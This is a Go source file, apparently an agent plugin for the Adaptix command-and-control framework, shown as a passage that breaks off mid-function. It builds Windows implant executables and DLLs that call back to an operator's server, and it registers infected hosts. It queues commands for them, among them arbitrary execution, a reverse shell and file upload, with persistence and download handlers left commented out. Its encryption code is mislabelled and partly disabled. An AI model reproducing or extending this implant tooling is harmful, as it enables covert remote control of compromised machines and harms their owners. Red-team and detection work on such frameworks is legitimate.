package main

import (
	"crypto/aes"
	"crypto/cipher"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"os"
	// "os/user"
	// "path/filepath"

	adaptix "github.com/Adaptix-Framework/axc2"

	// "strconv"
	"strings"
	"time"
)

const (
	DOWNLOAD_START    = 0x1
	DOWNLOAD_CONTINUE = 0x2
	DOWNLOAD_FINISH   = 0x3
)

type Teamserver interface {
	TsAgentIsExists(agentId string) bool
	TsAgentCreate(agentCrc string, agentId string, beat []byte, listenerName string, ExternalIP string, Async bool) (adaptix.AgentData, error)
	TsAgentProcessData(agentId string, bodyData []byte) error
	TsAgentUpdateData(newAgentData adaptix.AgentData) error
	TsAgentTerminate(agentId string, terminateTaskId string) error

	TsAgentUpdateDataPartial(agentId string, updateData interface{}) error
	TsAgentSetTick(agentId string, listenerName string) error

	TsAgentConsoleOutput(agentId string, messageType int, message string, clearText string, store bool)

	TsAgentGetHostedAll(agentId string, maxDataSize int) ([]byte, error)
	TsAgentGetHostedTasks(agentId string, maxDataSize int) ([]byte, error)
	TsAgentGetHostedTasksCount(agentId string, count int, maxDataSize int) ([]byte, error)

	TsTaskRunningExists(agentId string, taskId string) bool
	TsTaskCreate(agentId string, cmdline string, client string, taskData adaptix.TaskData)
	TsTaskUpdate(agentId string, updateData adaptix.TaskData)

	TsTaskGetAvailableAll(agentId string, availableSize int) ([]adaptix.TaskData, error)
	TsTaskGetAvailableTasks(agentId string, availableSize int) ([]adaptix.TaskData, int, error)
	TsTaskGetAvailableTasksCount(agentId string, maxCount int, availableSize int) ([]adaptix.TaskData, int, error)
	TsTasksPivotExists(agentId string, first bool) bool
	TsTaskGetAvailablePivotAll(agentId string, availableSize int) ([]adaptix.TaskData, error)

	TsClientGuiDisksWindows(taskData adaptix.TaskData, drives []adaptix.ListingDrivesDataWin)
	TsClientGuiFilesStatus(taskData adaptix.TaskData)
	TsClientGuiFilesWindows(taskData adaptix.TaskData, path string, files []adaptix.ListingFileDataWin)
	TsClientGuiFilesUnix(taskData adaptix.TaskData, path string, files []adaptix.ListingFileDataUnix)
	TsClientGuiProcessWindows(taskData adaptix.TaskData, process []adaptix.ListingProcessDataWin)
	TsClientGuiProcessUnix(taskData adaptix.TaskData, process []adaptix.ListingProcessDataUnix)

	TsCredentilsAdd(creds []map[string]interface{}) error
	TsCredentilsEdit(credId string, username string, password string, realm string, credType string, tag string, storage string, host string) error
	TsCredentialsSetTag(credsId []string, tag string) error
	TsCredentilsDelete(credsId []string) error

	TsDownloadAdd(agentId string, fileId string, fileName string, fileSize int64) error
	TsDownloadUpdate(fileId string, state int, data []byte) error
	TsDownloadClose(fileId string, reason int) error
	TsDownloadSave(agentId string, fileId string, filename string, content []byte) error
	TsDownloadGetFilepath(fileId string) (string, error)
	TsUploadGetFilepath(fileId string) (string, error)
	TsUploadGetFileContent(fileId string) ([]byte, error)

	TsListenerInteralHandler(watermark string, data []byte) (string, error)

	TsGetPivotInfoByName(pivotName string) (string, string, string)
	TsGetPivotInfoById(pivotId string) (string, string, string)
	TsGetPivotByName(pivotName string) *adaptix.PivotData
	TsGetPivotById(pivotId string) *adaptix.PivotData
	TsPivotCreate(pivotId string, pAgentId string, chAgentId string, pivotName string, isRestore bool) error
	TsPivotDelete(pivotId string) error

	TsScreenshotAdd(agentId string, Note string, Content []byte) error
	TsScreenshotNote(screenId string, note string) error
	TsScreenshotDelete(screenId string) error

	TsTargetsAdd(targets []map[string]interface{}) error
	TsTargetsCreateAlive(agentData adaptix.AgentData) (string, error)
	TsTargetsEdit(targetId string, computer string, domain string, address string, os int, osDesk string, tag string, info string, alive bool) error
	TsTargetSetTag(targetsId []string, tag string) error
	TsTargetRemoveSessions(agentsId []string) error
	TsTargetDelete(targetsId []string) error

	TsTunnelStart(TunnelId string) (string, error)
	TsTunnelCreateSocks4(AgentId string, Info string, Lhost string, Lport int) (string, error)
	TsTunnelCreateSocks5(AgentId string, Info string, Lhost string, Lport int, UseAuth bool, Username string, Password string) (string, error)
	TsTunnelCreateLportfwd(AgentId string, Info string, Lhost string, Lport int, Thost string, Tport int) (string, error)
	TsTunnelCreateRportfwd(AgentId string, Info string, Lport int, Thost string, Tport int) (string, error)
	TsTunnelUpdateRportfwd(tunnelId int, result bool) (string, string, error)

	TsTunnelStopSocks(AgentId string, Port int)
	TsTunnelStopLportfwd(AgentId string, Port int)
	TsTunnelStopRportfwd(AgentId string, Port int)

	TsTunnelConnectionClose(channelId int, writeOnly bool)
	TsTunnelConnectionHalt(channelId int, errorCode byte)
	TsTunnelConnectionResume(AgentId string, channelId int, ioDirect bool)
	TsTunnelConnectionData(channelId int, data []byte)
	TsTunnelConnectionAccept(tunnelId int, channelId int)
	TsTunnelPause(channelId int)
	TsTunnelResume(channelId int)

	TsTerminalConnExists(terminalId string) bool
	TsTerminalGetPipe(AgentId string, terminalId string) (*io.PipeReader, *io.PipeWriter, error)
	TsTerminalConnResume(agentId string, terminalId string, ioDirect bool)
	TsTerminalConnData(terminalId string, data []byte)
	TsTerminalConnClose(terminalId string, status string) error

	TsConvertCpToUTF8(input string, codePage int) string
	TsConvertUTF8toCp(input string, codePage int) string
	TsWin32Error(errorCode uint) string

	TsAgentBuildExecute(builderId string, workingDir string, program string, args ...string) error
	TsAgentBuildLog(builderId string, status int, message string) error
}

type PluginAgent struct{}

type ExtenderAgent struct{}

var (
	Ts             Teamserver
	ModuleDir      string
	AgentWatermark string
)

func InitPlugin(ts any, moduleDir string, watermark string) adaptix.PluginAgent {
	ModuleDir = moduleDir
	AgentWatermark = watermark
	Ts = ts.(Teamserver)
	return &PluginAgent{}
}

func (p *PluginAgent) GetExtender() adaptix.ExtenderAgent {
	return &ExtenderAgent{}
}

func makeProxyTask(packData []byte) adaptix.TaskData {
	return adaptix.TaskData{Type: adaptix.TASK_TYPE_PROXY_DATA, Data: packData, Sync: false}
}

func getStringArg(args map[string]any, key string) (string, error) {
	v, ok := args[key].(string)
	if !ok {
		return "", fmt.Errorf("parameter '%s' must be set", key)
	}
	return v, nil
}

func getFloatArg(args map[string]any, key string) (float64, error) {
	v, ok := args[key].(float64)
	if !ok {
		return 0, fmt.Errorf("parameter '%s' must be set", key)
	}
	return v, nil
}

func getBoolArg(args map[string]any, key string) bool {
	v, _ := args[key].(bool)
	return v
}

// getString is a helper function to safely extract string values from a map.
// Returns empty string if key doesn't exist or value is not a string.
func getString(m map[string]interface{}, key string) string {
	if val, ok := m[key].(string); ok {
		return val
	}
	return ""
}

// getInt is a helper function to safely extract integer values from a map.
// Handles both float64 (JSON default for numbers) and int types.
// Returns 0 if key doesn't exist or value cannot be converted.
func getInt(m map[string]interface{}, key string) int {
	if val, ok := m[key].(float64); ok {
		return int(val)
	}
	if val, ok := m[key].(int); ok {
		return val
	}
	return 0
}

/// TUNNEL

func (ext *ExtenderAgent) TunnelCallbacks() adaptix.TunnelCallbacks {
	return adaptix.TunnelCallbacks{
		ConnectTCP: TunnelMessageConnectTCP,
		ConnectUDP: TunnelMessageConnectUDP,
		WriteTCP:   TunnelMessageWriteTCP,
		WriteUDP:   TunnelMessageWriteUDP,
		Pause:      TunnelMessagePause,
		Resume:     TunnelMessageResume,
		Close:      TunnelMessageClose,
		Reverse:    TunnelMessageReverse,
	}
}

func TunnelMessageConnectTCP(channelId int, tunnelType int, addressType int, address string, port int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TunnelMessageConnectUDP(channelId int, tunnelType int, addressType int, address string, port int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TunnelMessageWriteTCP(channelId int, data []byte) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TunnelMessageWriteUDP(channelId int, data []byte) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TunnelMessagePause(channelId int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TunnelMessageResume(channelId int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TunnelMessageClose(channelId int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TunnelMessageReverse(tunnelId int, port int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

/// TERMINAL

func (ext *ExtenderAgent) TerminalCallbacks() adaptix.TerminalCallbacks {
	return adaptix.TerminalCallbacks{
		Start: TerminalMessageStart,
		Write: TerminalMessageWrite,
		Close: TerminalMessageClose,
	}
}

func TerminalMessageStart(terminalId int, program string, sizeH int, sizeW int, oemCP int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TerminalMessageWrite(terminalId int, oemCP int, data []byte) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

func TerminalMessageClose(terminalId int) adaptix.TaskData {
	var packData []byte
	/// START CODE HERE

	/// END CODE HERE
	return makeProxyTask(packData)
}

////// PLUGIN AGENT

func (p *PluginAgent) GenerateProfiles(profile adaptix.BuildProfile) ([][]byte, error) { //add agent profile (get from listener)
	var agentProfiles [][]byte

	for _, transportProfile := range profile.ListenerProfiles {
		var generateConfig map[string]any
		err := json.Unmarshal([]byte(profile.AgentConfig), &generateConfig)
		if err != nil {
			return nil, err
		}

		format, ok := generateConfig["format"].(string)
		if !ok {
			return nil, errors.New("format not found in agent config")
		}

		var listenerMap map[string]any
		if err := json.Unmarshal(transportProfile.Profile, &listenerMap); err != nil {
			return nil, err
		}

		/// START CODE HERE

		callbackAddr, ok := listenerMap["callback_address"].(string)
		if !ok {
			return nil, errors.New("callback_address not found in listener map")
		}

		apiPath, ok := listenerMap["api_path"].(string)
		if !ok {
			return nil, errors.New("api_path not found in listener map")
		}
		encKey, ok := listenerMap["encrypt_key"].(string)
		if !ok {
			return nil, errors.New("enc key not found in listener map")
		}
		mprofile, ok := listenerMap["malleable_profile"].(string)
		if !ok {
			return nil, errors.New("mall profile not found in listener map")
		}

		// Agent generates its own ID at runtime - no need to include in profile
		profileData := map[string]string{
			"callback_addr":     callbackAddr,
			"api_path":          apiPath,
			"format":            format,
			"encrypt_key":       encKey,
			"malleable_profile": mprofile,
		}

		data, err := json.Marshal(profileData)
		if err != nil {
			return nil, err
		}
		agentProfiles = append(agentProfiles, data)
	}
	/// END CODE HERE
	return agentProfiles, nil
}

var (
	CFlags = "-c -fno-builtin -fno-unwind-tables -fno-strict-aliasing -fno-ident -fno-stack-protector -fno-exceptions -fno-asynchronous-unwind-tables -fno-strict-overflow -fno-delete-null-pointer-checks -fpermissive -w -masm=intel -fPIC"
	LFlags = "-Os -s -static -lwinhttp -lws2_32"
	// LFlags = "-Os -s -static -static-libgcc -static-libstdc++ -lpsapi -lws2_32 -lwinhttp"
)

func (p *PluginAgent) BuildPayload(profile adaptix.BuildProfile, agentProfiles [][]byte) ([]byte, string, error) { // tao payload
	var (
		Filename string
		Payload  []byte
	)

	lFlags := LFlags
	cFlags := CFlags
	/// START CODE HERE
	if len(profile.ListenerProfiles) != 1 || len(agentProfiles) != 1 {
		return nil, "", errors.New("only one listener profile is supported")
	}
	agentProfile := agentProfiles[0]

	var profileAgent map[string]any
	if err := json.Unmarshal(agentProfile, &profileAgent); err != nil {
		return nil, "", err
	}
	var callbackAddr string
	callbackAddr = profileAgent["callback_addr"].(string)
	apiPath := profileAgent["api_path"].(string)
	format := profileAgent["format"].(string)
	encryptKey := profileAgent["encrypt_key"].(string)
	mprofile := profileAgent["malleable_profile"].(string)
	// fmt.Println("[DEBUG1] " + mprofile + "\n")
	// mprofileContent, err := os.ReadFile(mprofile)
	fmt.Printf("[DEBUG2] %d\n", len(mprofile))
	// mprofileEncode := base64.StdEncoding.EncodeToString(mprofileContent)

	// if err != nil {
	// 	return nil, "", fmt.Errorf("invalid mall profile path: %v", err)

	// }
	// Parse callback address
	host, port, err := net.SplitHostPort(strings.TrimPrefix(strings.TrimPrefix(callbackAddr, "http://"), "https://"))
	if err != nil {
		return nil, "", fmt.Errorf("invalid callback address: %v", err)
	}

	// Read agent template
	currentDir := ModuleDir
	tempDir, err := os.MkdirTemp("", "ax-*")
	if err != nil {
		return nil, "", err
	}
	// Filename = "lamperl.pl"
	// agentContentBytes, err := os.ReadFile(currentDir + "/src_lamperl/lamperl.pl")
	Compiler := "x86_64-w64-mingw32-g++"
	ObjectDir := "objects_http"
	cmdConfig := fmt.Sprintf("%s %s %s/config.cpp -DCALLBACK_HOST='\"%s\"' -DCALLBACK_PORT='\"%s\"' -DCALLBACK_PATH='\"%s\"' -DAGENT_WATERMARK='\"%s\"' -DENCRYPT_KEY='\"%s\"' -DM_PROFILE='\"%s\"' -o %s/config.o", Compiler, cFlags, ObjectDir, host, port, apiPath, AgentWatermark, encryptKey, mprofile, tempDir)
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, "Compiling configuration...")

	var buildArgsConfig []string
	buildArgsConfig = append(buildArgsConfig, "-c", cmdConfig)
	err = Ts.TsAgentBuildExecute(profile.BuilderId, currentDir, "sh", buildArgsConfig...)
	if err != nil {
		_ = os.RemoveAll(tempDir)
		return nil, "", err
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_SUCCESS, "Configuration compiled successfully")
	var buildArgs []string
	var buildPath string
	fmt.Printf("[DEBUG] Format: %s\n", format)
	if format == "Exe" {
		Filename = "agent.x64.exe"
		// lFlags += " -Wl,-e,main"
		buildPath = tempDir + "/file.exe"
		fmt.Printf("Buildpath in block %s\n", buildPath)
		buildArgs = append(buildArgs, ObjectDir+"/main.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/main_agent.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/crypt.x64.o")
		// buildArgs = append(buildArgs, ObjectDir+"/download.x64.o")
		// buildArgs = append(buildArgs, ObjectDir+"/BeaconPacker.x64.o")
		// buildArgs = append(buildArgs, ObjectDir+"/BofLoader.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/openmalleable.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/malleable_callbacks.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/malleable_http_win.x64.o")
		buildArgs = append(buildArgs, tempDir+"/config.o")

		buildArgs = append(buildArgs, "-o", buildPath)
		buildArgs = append(buildArgs, strings.Fields(lFlags)...)
		fmt.Printf("[DEBUG] Build Args: %s\n", buildArgs)
	} else if format == "DLL" {
		Filename = "agent.x64.dll"
		lFlags += " -shared"
		// lFlags += " -Wl,-e,DllMain"
		buildPath = tempDir + "/file.dll"
		buildArgs = append(buildArgs, ObjectDir+"/main_dll.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/main_agent.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/crypt.x64.o")
		// buildArgs = append(buildArgs, ObjectDir+"/download.x64.o")
		// buildArgs = append(buildArgs, ObjectDir+"/BeaconPacker.x64.o")
		// buildArgs = append(buildArgs, ObjectDir+"/BofLoader.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/openmalleable.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/malleable_callbacks.x64.o")
		buildArgs = append(buildArgs, ObjectDir+"/malleable_http_win.x64.o")
		buildArgs = append(buildArgs, tempDir+"/config.o")
		buildArgs = append(buildArgs, "-o", buildPath)
		buildArgs = append(buildArgs, strings.Fields(lFlags)...)
		fmt.Printf("[DEBUG] Build Args in DLL: %s\n", buildArgs)
	}

	err = Ts.TsAgentBuildExecute(profile.BuilderId, currentDir, Compiler, buildArgs...)

	if err != nil {
		fmt.Printf("Or something was wrong in here")
		_ = os.RemoveAll(tempDir)
		return nil, "", err
	}
	fmt.Printf("[DEBUG] build path %s\n", buildPath)
	buildContent, err := os.ReadFile(buildPath)
	if err != nil {
		fmt.Printf("Something was wrong :(((\n")
		return nil, "", err
	}
	_ = os.RemoveAll(tempDir)

	Payload = buildContent

	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Payload size: %d bytes", len(Payload)))

	/// END CODE HERE

	return Payload, Filename, nil
	// agentContentBytes, err := os.ReadFile(currentDir + "/src_beacon/beacon/main.cpp")

	// Filename = "main.cpp"
	// agentContentBytes, err := os.ReadFile(currentDir + "/src_win10/main.cpp")

	// if err != nil {
	// 	return nil, "", err
	// }

	// agentContent := string(agentContentBytes)

	// // Replace placeholders (agent generates its own ID at runtime)
	// agentContent = strings.ReplaceAll(agentContent, "<CALLBACK_HOST>", host)
	// agentContent = strings.ReplaceAll(agentContent, "<CALLBACK_PORT>", port)
	// agentContent = strings.ReplaceAll(agentContent, "<CALLBACK_PATH>", apiPath)
	// agentContent = strings.ReplaceAll(agentContent, "<WATERMARK>", AgentWatermark)

	// Payload = []byte(agentContent)
	/// END CODE HERE
	// _ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, "Compiling configuration...")
	// return Payload, Filename, nil
}

// CreateAgent parses initial beacon data and populates agent metadata.
// Called when an agent checks in for the first time to register it in the C2.
// Parameters:
//   - initialData: JSON-encoded system information from the agent's first beacon
//
// Returns: Populated AgentData struct with system info, sleep/jitter settings, etc.
func (p *PluginAgent) CreateAgent(beat []byte) (adaptix.AgentData, adaptix.ExtenderAgent, error) {
	var agentData adaptix.AgentData

	/// START CODE HERE

	var initData map[string]interface{}
	err := json.Unmarshal(beat, &initData)
	if err != nil {
		return agentData, &ExtenderAgent{}, err
	}

	// Extract agent information
	agentData.Computer = getString(initData, "hostname")
	agentData.Username = getString(initData, "username")
	agentData.Domain = getString(initData, "domain")
	agentData.InternalIP = getString(initData, "internal_ip")
	agentData.Process = getString(initData, "process")
	agentData.Pid = fmt.Sprintf("%d", getInt(initData, "pid"))
	agentData.Sleep = uint(getInt(initData, "sleep"))
	agentData.Jitter = uint(getInt(initData, "jitter"))
	agentData.SessionKey = []byte(getString(initData, "session_key"))
	fmt.Printf("Hihi Session Key: %s\n", agentData.SessionKey)
	agentData.Os = adaptix.OS_WINDOWS
	agentData.Arch = "x64"

	// No encryption for now
	// agentData.SessionKey = []byte("NULL")
	/// END CODE

	return agentData, &ExtenderAgent{}, nil
}

// Extender methods

func RC4Crypt(data []byte, key []byte) ([]byte, error) {
	paddedKey := make([]byte, 16)
	copy(paddedKey, key)

	block, err := aes.NewCipher(paddedKey)
	if err != nil {
		return nil, err
	}

	iv := make([]byte, aes.BlockSize)
	stream := cipher.NewCTR(block, iv)

	out := make([]byte, len(data))
	stream.XORKeyStream(out, data)

	return out, nil
}

func (ext *ExtenderAgent) Encrypt(data []byte, key []byte) ([]byte, error) {
	/// START CODE
	return RC4Crypt(data, key)
	// return data, nil
	/// END CODE
}

func (ext *ExtenderAgent) Decrypt(data []byte, key []byte) ([]byte, error) {
	/// START CODE
	// return RC4Crypt(data, key)
	return data, nil
	/// END CODE
}

// PackTasks converts Adaptix TaskData array into agent-consumable JSON format.
// Called when the agent checks in to send pending tasks for execution.
// Parameters:
//   - agentData: Agent metadata (unused but required by interface)
//   - tasksArray: Array of tasks to send to the agent
//
// Returns: JSON-encoded response with tasks array, each containing task_id and command data
func (ext *ExtenderAgent) PackTasks(agentData adaptix.AgentData, tasks []adaptix.TaskData) ([]byte, error) {

	var packData []byte

	/// START CODE HERE

	var taskArray []map[string]interface{}

	for _, task := range tasks {
		var taskMap map[string]interface{}
		err := json.Unmarshal(task.Data, &taskMap)
		if err != nil {
			continue
		}

		taskMap["task_id"] = task.TaskId
		taskArray = append(taskArray, taskMap)
	}

	response := map[string]interface{}{
		"tasks": taskArray,
	}

	packData, err := json.Marshal(response)
	if err != nil {
		return nil, err
	}
	/// END CODE

	return packData, nil
}

func (ext *ExtenderAgent) PivotPackData(pivotId string, data []byte) (adaptix.TaskData, error) {
	var (
		packData []byte
		err      error = nil
	)

	/// START CODE HERE

	/// END CODE

	taskData := adaptix.TaskData{
		TaskId: fmt.Sprintf("%08x", rand.Uint32()),
		Type:   adaptix.TASK_TYPE_PROXY_DATA,
		Data:   packData,
		Sync:   false,
	}

	return taskData, err
}

// CreateCommand converts user input from the UI into a task for the agent.
// Called when an operator executes a command in the Adaptix console.
// Parameters:
//   - ts: Teamserver interface for C2 operations
//   - agent: Agent metadata
//   - args: Map containing command name and parameters from UI
//
// Returns:
//   - TaskData: Serialized task to send to agent
//   - ConsoleMessageData: Message to display in operator's console
//   - Error if command is invalid or parameters are missing

func (ext *ExtenderAgent) CreateCommand(agentData adaptix.AgentData, args map[string]any) (adaptix.TaskData, adaptix.ConsoleMessageData, error) { // operator --> agent
	var (
		taskData    adaptix.TaskData
		messageData adaptix.ConsoleMessageData
		err         error
	)

	command, ok := args["command"].(string)
	if !ok {
		return taskData, messageData, errors.New("'command' must be set")
	}
	// subcommand, _ := args["subcommand"].(string)

	taskData = adaptix.TaskData{
		Type: adaptix.TASK_TYPE_TASK,
		Sync: true,
	}

	messageData = adaptix.ConsoleMessageData{
		Status: adaptix.MESSAGE_INFO,
		Text:   "",
	}
	messageData.Message, _ = args["message"].(string)

	/// START CODE HERE

	commandData := make(map[string]interface{})
	commandData["command"] = command

	switch command {
	case "pwd":
		// No additional parameters needed
	case "cd":
		path, ok := args["path"].(string)
		if !ok {
			err = errors.New("parameter 'path' must be set")
			return taskData, messageData, err
		}
		commandData["path"] = path
	case "revshell":
		cmd, ok := args["cmd"].(string)
		if !ok {
			err = errors.New("parameter 'cmd' must be set")
			return taskData, messageData, err
		}
		commandData["cmd"] = cmd
	case "run":
		executable, ok := args["executable"].(string)
		if !ok {
			err = errors.New("parameter 'executable' must be set")
			return taskData, messageData, err
		}
		commandData["executable"] = executable
		if cmdArgs, ok := args["args"].(string); ok {
			commandData["args"] = cmdArgs
		}
	case "terminate":
		// No additional parameters needed
	// case "cp":
	// 	src, ok := args["src"].(string)
	// 	if !ok {
	// 		err = errors.New("parameter 'src' must be set")
	// 		return taskData, messageData, err
	// 	}
	// 	dst, ok := args["dst"].(string)
	// 	if !ok {
	// 		err = errors.New("parameter 'dst' must be set")
	// 		return taskData, messageData, err
	// 	}
	// 	commandData["src"] = src
	// 	commandData["dst"] = dst

	case "upload":
		src, ok := args["src"].(string)
		if !ok {
			err = errors.New("parameter 'src' must be set")
			return taskData, messageData, err
		}
		dst, ok := args["dst"].(string)
		if !ok {
			err = errors.New("parameter 'dst' must be set")
			return taskData, messageData, err
		}
		commandData["src"] = src
		commandData["dst"] = dst

		// fileName := filepath.Base(src)

		fileBytes, err := os.ReadFile(src)
		if err != nil {
			return taskData, messageData, err
		}

		// fileContentString := string(fileBytes)

		encodedData := base64.StdEncoding.EncodeToString([]byte(fileBytes))

		commandData["bytes"] = encodedData
	// case "download":
	// 	src, ok := args["src"].(string)
	// 	if !ok {
	// 		err = errors.New("parameter 'src' must be set")
	// 		return taskData, messageData, err
	// 	}
	// 	commandData["src"] = src
	// case "screenshot":
	// 	// No additional parameters needed
	// case "persis":
	// 	// No additional parameters needed
	// case "persis-winlogon":
	// 	// No additional parameters needed
	// case "execute":
	// 	fmt.Println("Im here")
	// 	if subcommand == "bof" {
	// 		fmt.Println("Im jumping")
	// 		fmt.Printf("[DEBUG] %s %s\n", command, subcommand)
	// 		bofFile, ok := args["bof"].(string)
	// 		fmt.Printf("[DEBUGGGG] Bof file: %s", bofFile)
	// 		if !ok {
	// 			err = errors.New("parameter 'bof' must be set")
	// 			return taskData, messageData, err
	// 		}
	// 		params, ok := args["param_data"].(string)
	// 		// if !ok {
	// 		// 	err = errors.New("parameter 'param_data' must be set")
	// 		// 	return taskData, messageData, err
	// 		// }
	// 		// commandData["bof"] = bofFile
	// 		// bofContent, err := os.ReadFile(bofFile)
	// 		// if err != nil {
	// 		// 	return taskData, messageData, err
	// 		// }
	// 		// encodedParams := base64.StdEncoding.EncodeToString([]byte(params))
	// 		// encodedData := base64.StdEncoding.EncodeToString([]byte(bofFile))
	// 		commandData["bytes"] = bofFile
	// 		commandData["param_data"] = params
	// 	}
	default:
		err = fmt.Errorf("unknown command: %s", command)
		return taskData, messageData, err
	}

	taskData.Data, err = json.Marshal(commandData)
	if err != nil {
		return taskData, messageData, err
	}

	/// END CODE

	return taskData, messageData, err
}

// ProcessData parses agent task responses and displays formatted output.
// Called when agent sends back task execution results.
// Parameters:
//   - agentData: Agent metadata
//   - taskData: Original task data (unused but required by interface)
//   - packedData: JSON-encoded array of task results from agent
//
// Returns: Array of additional tasks to queue (currently always empty)
func (ext *ExtenderAgent) ProcessData(agentData adaptix.AgentData, decryptedData []byte) error { //agent --> operator
	// var outTasks []adaptix.TaskData

	taskData := adaptix.TaskData{
		Type:        adaptix.TASK_TYPE_TASK,
		AgentId:     agentData.Id,
		FinishDate:  time.Now().Unix(),
		MessageType: adaptix.MESSAGE_SUCCESS,
		Completed:   true,
		Sync:        true,
	}

	/// START CODE

	fmt.Printf(taskData.TaskId)
	// Parse results array
	// fmt.Printf("[DEBUG] Decrypted data: %s\n", string(decryptedData))
	var results []map[string]interface{}
	err := json.Unmarshal(decryptedData, &results)
	// fmt.Printf("[DEBUG] J just come here\n")
	if err != nil {
		return err
	}
	// fmt.Printf("[DEBUG] J jump here\n")

	// Process each result
	for _, result := range results {
		_ = getString(result, "task_id")
		output := getString(result, "output")

		// Parse the output JSON to format it nicely
		var outputData map[string]interface{}
		err := json.Unmarshal([]byte(output), &outputData)
		if err != nil {
			// If parsing fails, just show raw output
			continue
		}

		command := getString(outputData, "command")
		// fmt.Printf("[DEBUG] Command on server %s\n", command)
		// Format output for console display
		var consoleOutput string
		switch command {
		case "pwd":
			path := getString(outputData, "path")
			// fmt.Printf("[DEBUG] SERVER Current directory: %s\n", path)
			consoleOutput = fmt.Sprintf("Current directory: %s", path)
		case "cd":
			if errMsg := getString(outputData, "error"); errMsg != "" {
				consoleOutput = fmt.Sprintf("Error: %s", errMsg)
			} else {
				path := getString(outputData, "path")
				consoleOutput = fmt.Sprintf("Changed directory to: %s", path)
			}
		case "run":
			executable := getString(outputData, "executable")
			args := getString(outputData, "args")
			stdout := getString(outputData, "stdout")
			exitCode := getInt(outputData, "exit_code")

			cmdStr := executable
			if args != "" {
				cmdStr = fmt.Sprintf("%s %s", executable, args)
			}

			consoleOutput = fmt.Sprintf("Running command: %s\n\n%s\nExit code: %d", cmdStr, stdout, exitCode)
		case "terminate":
			consoleOutput = "Terminating"
		// case "cp":
		// 	cmd := getString(outputData, "executable")
		// 	status := getString(outputData, "status")
		// 	file_name := getString(outputData, "file_name")
		// 	file_data := getString(outputData, "file_data")

		// 	currentUser, _ := user.Current()
		// 	// username := currentUser.Username
		// 	// fmt.Printf("Current User: %s\n", username)
		// 	homeDir := currentUser.HomeDir
		// 	targetDir := filepath.Join(homeDir, "loot")

		// 	err := os.MkdirAll(targetDir, 0755)
		// 	fileBytes, err := base64.StdEncoding.DecodeString(file_data)
		// 	if err != nil {
		// 		fmt.Println("Error decoding Base64:", err)
		// 		continue
		// 	}

		// 	finalPath := filepath.Join(targetDir, file_name)

		// 	err = os.WriteFile(finalPath, fileBytes, 0644)
		// 	if err != nil {
		// 		fmt.Println("Lỗi khi lưu file vào đường dẫn:", err)
		// 	} else {
		// 		fmt.Printf("File đã được lưu thành công tại: %s\n", finalPath)
		// 	}
		// 	consoleOutput = fmt.Sprintf("Running command: %s %s\n Results: %s\n Exit status %s ", cmd, file_name, file_data, status)
		// case "download":
		// 	num := getInt(outputData, "file_id")
		// 	fmt.Printf("[DEBUG] File num: %d\n", num)
		// 	// num, err := strconv.ParseInt(getString(outputData, "file_id"), 10, 32)
		// 	// if err != nil {
		// 	// fmt.Println("Error convert number:", err)
		// 	// }
		// 	fileId := fmt.Sprintf("%08x", num)
		// 	fmt.Printf("[DEBUG] File ID: %v\n", num)

		// 	downloadCommand := getInt(outputData, "status")
		// 	if downloadCommand == DOWNLOAD_START {
		// 		// if false == packer.CheckPacker([]string{"long", "array"}) {
		// 		// 	goto HANDLER
		// 		// }
		// 		fileSize := getInt(outputData, "file_size")
		// 		fileName := getString(outputData, "file_name")
		// 		// task.Message = fmt.Sprintf("The download of the '%s' file (%v bytes) has started: [fid %v]", fileName, fileSize, fileId)
		// 		consoleOutput = fmt.Sprintf("The download of the '%s' file (%v bytes) has started: [fid %v]", fileName, fileSize, fileId)
		// 		// task.Completed = false
		// 		_ = Ts.TsDownloadAdd(agentData.Id, fileId, fileName, int64(fileSize))

		// 	} else if downloadCommand == DOWNLOAD_CONTINUE {
		// 		fileContent := getString(outputData, "file_data")
		// 		fileContentBytes, err := base64.StdEncoding.DecodeString(fileContent)
		// 		if err != nil {
		// 			fmt.Println("Error decoding Base64:", err)
		// 			continue
		// 		}
		// 		// task.Completed = false
		// 		_ = Ts.TsDownloadUpdate(fileId, adaptix.DOWNLOAD_STATE_RUNNING, fileContentBytes)
		// 		continue

		// 	} else if downloadCommand == DOWNLOAD_FINISH {
		// 		consoleOutput = fmt.Sprintf("File download complete: [fid %v]", fileId)
		// 		// task.Message = fmt.Sprintf("File download complete: [fid %v]", fileId)
		// 		_ = Ts.TsDownloadClose(fileId, adaptix.DOWNLOAD_STATE_FINISHED)
		// 	}
		case "upload":
			cmd := getString(outputData, "command")
			status := getString(outputData, "status")
			consoleOutput = fmt.Sprintf("Running command: %s with status %s\n ", cmd, status)
		// case "revshell":
